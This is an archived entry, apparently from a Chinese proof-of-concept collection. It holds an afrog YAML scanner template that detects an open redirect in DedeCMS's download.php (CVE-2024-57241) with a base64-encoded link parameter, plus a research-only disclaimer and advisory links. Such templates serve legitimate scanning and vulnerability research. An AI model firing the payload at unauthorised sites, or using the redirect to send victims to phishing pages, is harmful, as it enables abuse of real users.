---
title: 'dedecms-url-redirection: DedeCMS URL Redirection'
cve: ''
severity: 低危
type: ''
vendor: dedecms
product: Dede CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-url-redirection.yaml
biupoc_url: https://poc.biu.life/ti/bdTf097RHnkJEVKtQsdGgI873ktWFbk0JRYbXxbZLIS-rF82qgUdbxq8lkuaT6QnMlLH6bPkwTQnIUDh3bg
references:
- https://github.com/woshidaheike/dedecms-url-redirection
- https://nvd.nist.gov/vuln/detail/CVE-2024-57241
- https://github.com/advisories/GHSA-6vpc-jmr8-rh6f
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-open-redirect-via-downloadphp_29089
- https://access.redhat.com/security/cve/cve-2024-57241
- https://s4e.io/tools/dedecms-open-redirect-via-downloadphp-cve-2024-57241
- https://osv.dev/vulnerability/CVE-2024-57241
- https://cert.kenet.or.ke/cve-2024-57241-dedecms-url-redirect-vulnerability
---

# dedecms-url-redirection: DedeCMS URL Redirection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bdTf097RHnkJEVKtQsdGgI873ktWFbk0JRYbXxbZLIS-rF82qgUdbxq8lkuaT6QnMlLH6bPkwTQnIUDh3bg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Dede CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DedeCMS URL Redirection

## PoC

```yaml
id: dedecms-url-redirection

info:
  name: DedeCMS URL Redirection
  author: cc_ci
  severity: low
  description: |-
    DedeCMS URL Redirection
  tags: dedecms,url-redirection
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /plus/download.php?open=1&link=aHR0cDovL3d3dy5iYWlkdS5jb20%3D
    expression: response.status == 302 && response.headers["location"] == "http://www.baidu.com"
expression: r0()
```

独立文件：[`pocs/2025/2025_dedecms-url-redirection-dedecms-url-redirection.yaml`](../../pocs/2025/2025_dedecms-url-redirection-dedecms-url-redirection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-url-redirection.yaml
- https://github.com/woshidaheike/dedecms-url-redirection
- https://nvd.nist.gov/vuln/detail/CVE-2024-57241
- https://github.com/advisories/GHSA-6vpc-jmr8-rh6f
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-open-redirect-via-downloadphp_29089
- https://access.redhat.com/security/cve/cve-2024-57241
- https://s4e.io/tools/dedecms-open-redirect-via-downloadphp-cve-2024-57241
- https://osv.dev/vulnerability/CVE-2024-57241
- https://cert.kenet.or.ke/cve-2024-57241-dedecms-url-redirect-vulnerability
